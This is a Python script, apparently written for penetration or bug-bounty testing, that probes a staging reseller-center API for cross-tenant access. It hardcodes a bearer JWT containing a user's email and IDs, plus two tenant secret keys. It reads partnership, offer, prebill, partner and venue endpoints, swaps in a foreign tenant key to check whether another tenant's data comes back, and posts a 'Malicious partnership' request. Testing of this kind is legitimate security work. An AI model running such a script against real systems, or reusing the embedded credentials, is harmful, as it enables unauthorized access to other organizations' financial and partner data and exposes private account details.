import requests
import json

JWT = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1ODE0MDQsImlhdCI6MTc3MDU3NzgwNCwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiIxNzIyMzEwMi0xZmQ4LTQzOTItODBhOS0xYzAyMzI1NDRkYTAiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJSRUZSRVNIX1RPS0VOIiwidHR5IjoiYXQiLCJlbWFpbCI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImVtYWlsX3ZlcmlmaWVkIjp0cnVlLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJnYXVjaGlpeUBpbnRpZ3JpdGkubWUiLCJyb2xlcyI6WyJkZWZhdWx0IHVzZXIgcm9sZSJdLCJhdXRoX3RpbWUiOjE3NzA1NzU5NjgsInNjb3BlIjoib3BlbmlkIG9mZmxpbmVfYWNjZXNzIiwiYXBwbGljYXRpb25JZCI6ImJkNDI3OWRhLTdlYTUtNDdkMC04MWVlLTgzZTk3MjliZDkxMSIsInRpZCI6IjRkZmIyMmQ2LTVhYzMtNDg5Mi1iZmYyLTZhZjY2NjA4ZmRlOCIsInNpZCI6IjZkMGIxNGY5LTI3MzktNGFmMC05MmJmLWE0ZDY1NzAyNDYwOSIsImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIiwicmVmcmVzaF90b2tlbiJdfQ.ViopOXQkV3Hjqlx74GuD0PsZkaTvjqPuIZFYyBxtD6U'
KEY = '0L9t62StCEGkIW5mOu8JvQ=='
OTHERKEY = 'U4UZXl6SHESlNbYGxlKUFw=='

def h(key=KEY): 
    return {
        'Authorization': f'Bearer {JWT}', 
        'x-tenantsecretkey': key, 
        'Content-Type': 'application/json',
        'X-Web-App': 'enviso-sales'
    }

BASE = 'https://api.staging-enviso.io'

print('=' * 70)
print('RESELLER CENTER API STATE MANIPULATION')
print('=' * 70)
print()

# Partnership requests
print('[1] Partnership requests:')
r = requests.get(f'{BASE}/resellercenterapi/v1/partnership-requests?page=0&perpage=25', headers=h())
print(f'Status: {r.status_code}')
if r.status_code == 200:
    print(r.text[:400])
print()

# Create partnership request
print('[2] Create partnership request:')
r = requests.post(f'{BASE}/resellercenterapi/v1/partnership-requests', headers=h(), json={
    'venueId': 2459,
    'message': 'Test partnership'
})
resp = r.text[:200] if r.text else 'empty'
print(f'Create: {r.status_code} - {resp}')

# Cross-tenant partnership request
print('[3] Cross-tenant partnership request:')
r = requests.post(f'{BASE}/resellercenterapi/v1/partnership-requests', headers=h(OTHERKEY), json={
    'venueId': 2459,
    'message': 'Malicious partnership'
})
print(f'Cross-tenant: {r.status_code}')

print()
print('[4] Offer requests:')
r = requests.get(f'{BASE}/resellercenterapi/v1/offer-requests?page=0&perpage=25', headers=h())
print(f'Status: {r.status_code}')
if r.status_code == 200:
    print(r.text[:400])

print()
print('[5] Prebills (financial):')
r = requests.get(f'{BASE}/resellercenterapi/v1/prebills?page=0&perpage=25', headers=h())
print(f'Status: {r.status_code}')
if r.status_code == 200:
    print(r.text[:300])

print()
print('[6] My partners:')
r = requests.get(f'{BASE}/resellercenterapi/v1/my-partners?page=0&perpage=25', headers=h())
print(f'Status: {r.status_code}')
if r.status_code == 200:
    print(r.text[:300])

print()
print('[7] Cross-tenant partner access:')
r = requests.get(f'{BASE}/resellercenterapi/v1/my-partners?page=0&perpage=25', headers=h(OTHERKEY))
print(f'Status with foreign key: {r.status_code}')
if r.status_code == 200:
    print('[!!!] Cross-tenant partner data exposed!')
    print(r.text[:300])

print()
print('[8] Venues list:')
r = requests.get(f'{BASE}/resellercenterapi/v1/venues?page=0&perpage=50', headers=h())
print(f'Status: {r.status_code}')
if r.status_code == 200:
    data = r.json()
    if 'items' in data:
        for item in data['items'][:3]:
            print(f"  Venue: {item.get('name', '?')} (ID: {item.get('id', '?')})")

print()
print('[9] Testing venue enumeration with different tenant:')
r = requests.get(f'{BASE}/resellercenterapi/v1/venues?page=0&perpage=50', headers=h(OTHERKEY))
print(f'Cross-tenant venues: {r.status_code}')
